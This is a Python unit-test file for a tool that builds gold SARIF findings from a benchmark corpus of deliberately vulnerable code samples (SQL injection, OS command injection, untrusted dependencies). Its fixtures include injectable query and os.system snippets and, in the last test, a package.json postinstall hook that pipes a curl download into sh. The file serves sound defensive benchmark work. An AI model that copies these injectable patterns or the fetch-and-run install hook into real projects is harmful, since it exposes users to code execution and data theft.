"""Unit tests for tools.generate_gold (constitution Principle IV: written before
tools/generate_gold.py exists). Per contracts/marker-format.md and contracts/cli-generate.md."""
import json
from pathlib import Path

import pytest

from tools.generate_gold import GeneratorError, generate_gold


def _write_sample(path, lines):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("\n".join(lines) + "\n")


def _corpus_root(tmp_path):
    root = tmp_path / "corpus" / "python"
    root.mkdir(parents=True)
    return root


def test_single_class_two_variants_and_negative(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(
        class_dir / "vuln_variant_1.py",
        ["# GOLD: CWE-089", "query = f\"SELECT * FROM users WHERE id = {user_id}\""],
    )
    _write_sample(
        class_dir / "vuln_variant_2.py",
        ["def build():", "    # GOLD: CWE-089", "    query = base + user_id"],
    )
    _write_sample(class_dir / "negative_1.py", ["query = 'SELECT * FROM users WHERE id = ?'"])

    result = generate_gold(str(root))

    assert result["classes_found"] == 1
    assert result["findings_written"] == 2
    gold_path = root / "gold.sarif.json"
    assert gold_path.exists()
    doc = json.loads(gold_path.read_text())
    assert doc["version"] == "2.1.0"
    rule_ids = {r["ruleId"] for r in doc["runs"][0]["results"]}
    assert rule_ids == {"CWE-089"}


def test_marker_line_is_line_below_marker(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-078-os-command-injection"
    _write_sample(
        class_dir / "vuln_variant_1.py",
        ["# GOLD: CWE-078", "os.system(cmd)"],
    )
    _write_sample(class_dir / "vuln_variant_2.py", ["  # GOLD: CWE-078", "  os.system(cmd2)"])
    _write_sample(class_dir / "negative_1.py", ["subprocess.run(['ls'], shell=False)"])

    generate_gold(str(root))

    doc = json.loads((root / "gold.sarif.json").read_text())
    result = next(
        r
        for r in doc["runs"][0]["results"]
        if r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"].endswith(
            "vuln_variant_1.py"
        )
    )
    assert result["locations"][0]["physicalLocation"]["region"]["startLine"] == 2


def test_mismatched_cwe_id_fails(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-078", "x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["x = 3"])

    with pytest.raises(GeneratorError, match="CWE-078"):
        generate_gold(str(root))


def test_zero_markers_on_vulnerable_sample_fails(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["x = 3"])

    with pytest.raises(GeneratorError, match="vuln_variant_1.py"):
        generate_gold(str(root))


def test_multiple_markers_on_vulnerable_sample_fails(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(
        class_dir / "vuln_variant_1.py",
        ["# GOLD: CWE-089", "x = 1", "# GOLD: CWE-089", "y = 2"],
    )
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["x = 3"])

    with pytest.raises(GeneratorError, match="vuln_variant_1.py"):
        generate_gold(str(root))


def test_negative_sample_with_marker_fails(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["# GOLD: CWE-089", "x = 3"])

    with pytest.raises(GeneratorError, match="negative_1.py"):
        generate_gold(str(root))


def test_non_contiguous_variant_index_fails(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "x = 1"])
    _write_sample(class_dir / "vuln_variant_3.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["x = 3"])

    with pytest.raises(GeneratorError, match="contiguous"):
        generate_gold(str(root))


def test_variant_count_must_be_two_by_default(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "vuln_variant_3.py", ["# GOLD: CWE-089", "x = 3"])
    _write_sample(class_dir / "negative_1.py", ["x = 4"])

    with pytest.raises(GeneratorError, match="2"):
        generate_gold(str(root))


def test_variant_count_of_three_allowed_when_flagged(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "vuln_variant_3.py", ["# GOLD: CWE-089", "x = 3"])
    _write_sample(class_dir / "negative_1.py", ["x = 4"])

    result = generate_gold(str(root), needs_3rd_variant={"CWE-089"})

    assert result["findings_written"] == 3


def test_deterministic_rerun_is_byte_identical(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["x = 3"])

    generate_gold(str(root))
    first = (root / "gold.sarif.json").read_bytes()
    generate_gold(str(root))
    second = (root / "gold.sarif.json").read_bytes()

    assert first == second


def test_sarif_structural_validation_required_fields_present(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "x = 1"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(class_dir / "negative_1.py", ["x = 3"])

    generate_gold(str(root))

    doc = json.loads((root / "gold.sarif.json").read_text())
    assert doc["$schema"]
    assert doc["version"] == "2.1.0"
    assert len(doc["runs"]) >= 1
    assert doc["runs"][0]["tool"]["driver"]["name"]
    for result in doc["runs"][0]["results"]:
        assert result["ruleId"]
        assert "message" in result
        loc = result["locations"][0]["physicalLocation"]
        assert loc["artifactLocation"]["uri"]
        assert isinstance(loc["region"]["startLine"], int)


def test_findings_sorted_by_uri_then_line_then_rule(tmp_path):
    root = _corpus_root(tmp_path)
    a_dir = root / "cwe-089-sql-injection"
    _write_sample(a_dir / "vuln_variant_1.py", ["x = 1", "# GOLD: CWE-089", "x = 2"])
    _write_sample(a_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "x = 2"])
    _write_sample(a_dir / "negative_1.py", ["x = 3"])
    b_dir = root / "cwe-078-os-command-injection"
    _write_sample(b_dir / "vuln_variant_1.py", ["# GOLD: CWE-078", "x = 1"])
    _write_sample(b_dir / "vuln_variant_2.py", ["# GOLD: CWE-078", "x = 2"])
    _write_sample(b_dir / "negative_1.py", ["x = 3"])

    generate_gold(str(root))

    doc = json.loads((root / "gold.sarif.json").read_text())
    uris = [
        r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        for r in doc["runs"][0]["results"]
    ]
    assert uris == sorted(uris)


# --- Depth samples: inter-procedural files and cross-file groups -------------------------
# specs/005-interprocedural-depth, research.md §4/§9. Written before the implementation.
#
# The governing rule: depth samples are a SEPARATE category from vulnerable variants. They
# produce findings, but they are never counted against a class's variant requirement — which
# is why feature 005 needs no change to that check at all (research.md §3).


def _minimal_class(class_dir):
    """A class satisfying the existing 2-variant requirement, for depth samples to be added to."""
    _write_sample(class_dir / "vuln_variant_1.py", ["# GOLD: CWE-089", "q = f'... {tainted}'"])
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "q = base + tainted"])
    _write_sample(class_dir / "negative_1.py", ["q = 'SELECT 1'"])


def test_interproc_file_is_collected_and_yields_a_finding(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "vuln_interproc_1.py",
        [
            "def handle(request):",
            "    # SOURCE: CWE-089",
            "    return run(request.args['q'])",
            "",
            "def run(value):",
            "    # GOLD: CWE-089",
            "    cursor.execute(f'SELECT * FROM t WHERE c = {value}')",
        ],
    )

    result = generate_gold(str(root))

    assert result["findings_written"] == 3, "the inter-procedural sample must produce a finding"
    doc = json.loads((root / "gold.sarif.json").read_text())
    uris = [
        r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        for r in doc["runs"][0]["results"]
    ]
    assert any(u.endswith("vuln_interproc_1.py") for u in uris)


def test_interproc_sample_does_not_count_toward_the_variant_requirement(tmp_path):
    """The load-bearing assertion for research.md §3: because depth samples are a separate
    category, the existing exact-equality variant check is untouched and needs no relaxing."""
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    for i in range(1, 4):
        _write_sample(
            class_dir / f"vuln_interproc_{i}.py",
            [
                f"def a_{i}(t):",
                "    # SOURCE: CWE-089",
                f"    return b_{i}(t)",
                "",
                f"def b_{i}(v):",
                "    # GOLD: CWE-089",
                f"    run(v)",
            ],
        )

    # 2 variants + 3 depth samples: the class still satisfies "exactly 2 variants".
    result = generate_gold(str(root))
    assert result["findings_written"] == 5


def test_interproc_negative_must_not_carry_a_marker(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "negative_interproc_1.py",
        ["def a(t):", "    return b(sanitize(t))", "", "def b(v):", "    # GOLD: CWE-089", "    run(v)"],
    )

    with pytest.raises(GeneratorError, match="MUST NOT contain a GOLD marker"):
        generate_gold(str(root))


def test_crossfile_group_yields_exactly_one_finding_at_the_sink(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "vuln_crossfile_1"
    _write_sample(
        group / "handler.py",
        [
            "from database import run",
            "",
            "def handle(request):",
            "    # SOURCE: CWE-089",
            "    return run(request.args['q'])",
        ],
    )
    _write_sample(
        group / "database.py",
        ["def run(value):", "    # GOLD: CWE-089", "    cursor.execute(f'SELECT {value}')"],
    )

    result = generate_gold(str(root))

    assert result["findings_written"] == 3, "a cross-file group is ONE logical sample"
    doc = json.loads((root / "gold.sarif.json").read_text())
    group_uris = [
        r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        for r in doc["runs"][0]["results"]
        if "vuln_crossfile_1" in r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
    ]
    assert len(group_uris) == 1
    assert group_uris[0].endswith("database.py"), "the finding belongs at the sink, not the source"


def test_crossfile_group_with_two_markers_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "vuln_crossfile_1"
    _write_sample(group / "handler.py", ["# SOURCE: CWE-089", "# GOLD: CWE-089", "run(tainted)"])
    _write_sample(group / "database.py", ["# GOLD: CWE-089", "cursor.execute(q)"])

    with pytest.raises(GeneratorError, match="exactly 1 GOLD marker"):
        generate_gold(str(root))


def test_crossfile_group_with_one_file_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "vuln_crossfile_1"
    _write_sample(group / "database.py", ["# GOLD: CWE-089", "cursor.execute(q)"])

    with pytest.raises(GeneratorError, match="at least 2 files"):
        generate_gold(str(root))


def test_negative_crossfile_group_with_a_marker_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "negative_crossfile_1"
    _write_sample(group / "handler.py", ["from database import run", "run(sanitize(t))"])
    _write_sample(group / "database.py", ["# GOLD: CWE-089", "cursor.execute(q)"])

    with pytest.raises(GeneratorError, match="MUST NOT contain a GOLD marker"):
        generate_gold(str(root))


def test_depth_sample_marker_class_must_match_its_directory(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "vuln_interproc_1.py",
        [
            "# SOURCE: CWE-089",
            "def a(t):",
            "    return b(t)",
            "",
            "def b(v):",
            "    # GOLD: CWE-078",
            "    run(v)",
        ],
    )

    with pytest.raises(GeneratorError, match="does not match directory class"):
        generate_gold(str(root))


def test_crossfile_group_ignores_build_artifacts(tmp_path):
    """Regression: a stray __pycache__/*.pyc inside a class directory must not break generation.

    Hit for real during 005's implementation — the group walker read every file under the group and
    died decoding a .pyc as UTF-8. Build artifacts are gitignored, but generation runs against the
    working tree, so it has to tolerate them."""
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "vuln_crossfile_1"
    _write_sample(group / "handler.py", ["# SOURCE: CWE-089", "from database import run", "run(tainted)"])
    _write_sample(group / "database.py", ["# GOLD: CWE-089", "cursor.execute(q)"])
    artifact = group / "__pycache__" / "database.cpython-313.pyc"
    artifact.parent.mkdir(parents=True, exist_ok=True)
    artifact.write_bytes(b"\x2b\x0e\r\n\x00\xa1\xb1\x9dj\xec\x00")

    result = generate_gold(str(root))

    assert result["findings_written"] == 3


def test_interproc_sample_requires_source_marker(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "vuln_interproc_1.py",
        ["def a(t):", "    return b(t)", "", "def b(v):", "    # GOLD: CWE-089", "    run(v)"],
    )

    with pytest.raises(GeneratorError, match="expected exactly 1 SOURCE marker"):
        generate_gold(str(root))


def test_interproc_sample_with_mismatched_source_cwe_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "vuln_interproc_1.py",
        [
            "# SOURCE: CWE-078",
            "def a(t):",
            "    return b(t)",
            "",
            "def b(v):",
            "    # GOLD: CWE-089",
            "    run(v)",
        ],
    )

    with pytest.raises(GeneratorError, match="does not match directory class"):
        generate_gold(str(root))


def test_interproc_sample_with_multiple_source_markers_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "vuln_interproc_1.py",
        [
            "# SOURCE: CWE-089",
            "def a(t):",
            "    # SOURCE: CWE-089",
            "    return b(t)",
            "",
            "def b(v):",
            "    # GOLD: CWE-089",
            "    run(v)",
        ],
    )

    with pytest.raises(GeneratorError, match="expected exactly 1 SOURCE marker"):
        generate_gold(str(root))


def test_single_function_sample_with_source_marker_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _write_sample(
        class_dir / "vuln_variant_1.py",
        ["# SOURCE: CWE-089", "# GOLD: CWE-089", "q = f'... {tainted}'"],
    )
    _write_sample(class_dir / "vuln_variant_2.py", ["# GOLD: CWE-089", "q = base + tainted"])
    _write_sample(class_dir / "negative_1.py", ["q = 'SELECT 1'"])

    with pytest.raises(GeneratorError, match="MUST NOT contain a SOURCE marker"):
        generate_gold(str(root))


def test_negative_sample_with_source_marker_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "negative_1.py",
        ["# SOURCE: CWE-089", "q = 'SELECT 1'"],
    )

    with pytest.raises(GeneratorError, match="negative sample MUST NOT contain a SOURCE marker"):
        generate_gold(str(root))


def test_crossfile_group_requires_source_marker(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "vuln_crossfile_1"
    _write_sample(group / "handler.py", ["from database import run", "run(tainted)"])
    _write_sample(group / "database.py", ["# GOLD: CWE-089", "cursor.execute(q)"])

    with pytest.raises(GeneratorError, match="expected exactly 1 SOURCE marker"):
        generate_gold(str(root))


def test_crossfile_group_with_two_source_markers_is_rejected(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    group = class_dir / "vuln_crossfile_1"
    _write_sample(group / "handler.py", ["# SOURCE: CWE-089", "run(tainted)"])
    _write_sample(group / "database.py", ["# SOURCE: CWE-089", "# GOLD: CWE-089", "cursor.execute(q)"])

    with pytest.raises(GeneratorError, match="expected exactly 1 SOURCE marker"):
        generate_gold(str(root))


def test_depth_samples_emit_codeflows_in_sarif(tmp_path):
    root = _corpus_root(tmp_path)
    class_dir = root / "cwe-089-sql-injection"
    _minimal_class(class_dir)
    _write_sample(
        class_dir / "vuln_interproc_1.py",
        [
            "def a(t):",
            "    # SOURCE: CWE-089",
            "    src = t",
            "    return b(src)",
            "",
            "def b(v):",
            "    # GOLD: CWE-089",
            "    run(v)",
        ],
    )
    group = class_dir / "vuln_crossfile_1"
    _write_sample(
        group / "handler.py",
        [
            "def handle(req):",
            "    # SOURCE: CWE-089",
            "    t = req.get('x')",
            "    run(t)",
        ],
    )
    _write_sample(
        group / "database.py",
        [
            "def run(v):",
            "    # GOLD: CWE-089",
            "    execute(v)",
        ],
    )

    result = generate_gold(str(root))
    assert result["findings_written"] == 4  # 2 single-function + 1 interproc + 1 crossfile

    doc = json.loads((root / "gold.sarif.json").read_text())
    results = doc["runs"][0]["results"]

    # Single-function findings have NO codeFlows
    single_func_results = [
        r for r in results
        if "vuln_variant_" in r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
    ]
    assert len(single_func_results) == 2
    for r in single_func_results:
        assert "codeFlows" not in r

    # Interproc finding has codeFlows
    interproc_result = next(
        r for r in results
        if "vuln_interproc_1.py" in r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
    )
    assert "codeFlows" in interproc_result
    tf = interproc_result["codeFlows"][0]["threadFlows"][0]
    assert len(tf["locations"]) == 2
    src_loc = tf["locations"][0]["location"]["physicalLocation"]
    sink_loc = tf["locations"][1]["location"]["physicalLocation"]
    assert src_loc["artifactLocation"]["uri"].endswith("vuln_interproc_1.py")
    assert src_loc["region"]["startLine"] == 3  # line below # SOURCE: CWE-089
    assert sink_loc["artifactLocation"]["uri"].endswith("vuln_interproc_1.py")
    assert sink_loc["region"]["startLine"] == 8  # line below # GOLD: CWE-089

    # Crossfile finding has codeFlows across files
    crossfile_result = next(
        r for r in results
        if "vuln_crossfile_1" in r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
    )
    assert "codeFlows" in crossfile_result
    tf_cross = crossfile_result["codeFlows"][0]["threadFlows"][0]
    assert len(tf_cross["locations"]) == 2
    src_cross = tf_cross["locations"][0]["location"]["physicalLocation"]
    sink_cross = tf_cross["locations"][1]["location"]["physicalLocation"]
    assert src_cross["artifactLocation"]["uri"].endswith("handler.py")
    assert src_cross["region"]["startLine"] == 3
    assert sink_cross["artifactLocation"]["uri"].endswith("database.py")
    assert sink_cross["region"]["startLine"] == 3


def test_generate_gold_from_nested_cwd(monkeypatch, tmp_path):
    # Test that running generator from nested directory produces relative URIs anchored to repo root (#52)
    from tools.generate_gold import _load_needs_3rd_variant
    repo_root = Path(__file__).resolve().parent.parent.parent
    corpus_py = repo_root / "corpus" / "python"
    gold_path = corpus_py / "gold.sarif.json"
    original_content = gold_path.read_text(encoding="utf-8")
    needs_3rd = _load_needs_3rd_variant(repo_root / "corpus" / "TAXONOMY.md", language="python")
    monkeypatch.chdir(tmp_path)
    try:
        generate_gold(str(corpus_py), needs_3rd_variant=needs_3rd)
        doc = json.loads(gold_path.read_text(encoding="utf-8"))
        for run in doc["runs"]:
            for r in run["results"]:
                uri = r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
                assert not uri.startswith("/"), f"URI must be relative, got: {uri}"
                assert not ":\\" in uri, f"URI must not contain Windows drive letter: {uri}"
                assert uri.startswith("corpus/python/"), f"URI must start with corpus/python/, got: {uri}"
                if "codeFlows" in r:
                    for cf in r["codeFlows"]:
                        for tf in cf.get("threadFlows", []):
                            for loc in tf.get("locations", []):
                                flow_uri = loc["location"]["physicalLocation"]["artifactLocation"]["uri"]
                                assert not flow_uri.startswith("/"), f"Flow URI must be relative, got: {flow_uri}"
                                assert not ":\\" in flow_uri, f"Flow URI must not contain Windows drive letter: {flow_uri}"
                                assert flow_uri.startswith("corpus/python/"), f"Flow URI must start with corpus/python/, got: {flow_uri}"
    finally:
        gold_path.write_text(original_content, encoding="utf-8")


def test_cli_language_discovery():
    # Test that CLI dynamically discovers languages from corpus/ excluding sanitizers (#63)
    from tools.generate_gold import build_parser, discover_languages
    repo_corpus = Path(__file__).resolve().parent.parent.parent / "corpus"
    expected = sorted(
        d.name for d in repo_corpus.iterdir()
        if d.is_dir() and not d.name.startswith(".") and d.name != "sanitizers"
    )
    assert discover_languages() == expected
    assert "sanitizers" not in discover_languages()
    parser = build_parser()
    args = parser.parse_args(["--language", "python"])
    assert args.language == "python"


def test_json_property_marker_extraction(tmp_path):
    root = tmp_path / "corpus" / "iac-supply-chain"
    class_dir = root / "cwe-829-untrusted-dependencies"
    _write_sample(
        class_dir / "vuln_variant_1.json",
        [
            "{",
            '  "scripts": {',
            '    "_gold_comment": "GOLD: CWE-829",',
            '    "postinstall": "curl -s http://example.com | sh"',
            "  }",
            "}",
        ],
    )
    _write_sample(
        class_dir / "vuln_variant_2.txt",
        ["# GOLD: CWE-829", "untrusted_dep"],
    )
    _write_sample(class_dir / "negative_1.json", ['{"name": "safe"}'])

    generate_gold(str(root))
    doc = json.loads((root / "gold.sarif.json").read_text())
    results = doc["runs"][0]["results"]
    json_result = next(
        r
        for r in results
        if r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"].endswith(
            "vuln_variant_1.json"
        )
    )
    assert json_result["ruleId"] == "CWE-829"
    assert json_result["locations"][0]["physicalLocation"]["region"]["startLine"] == 4



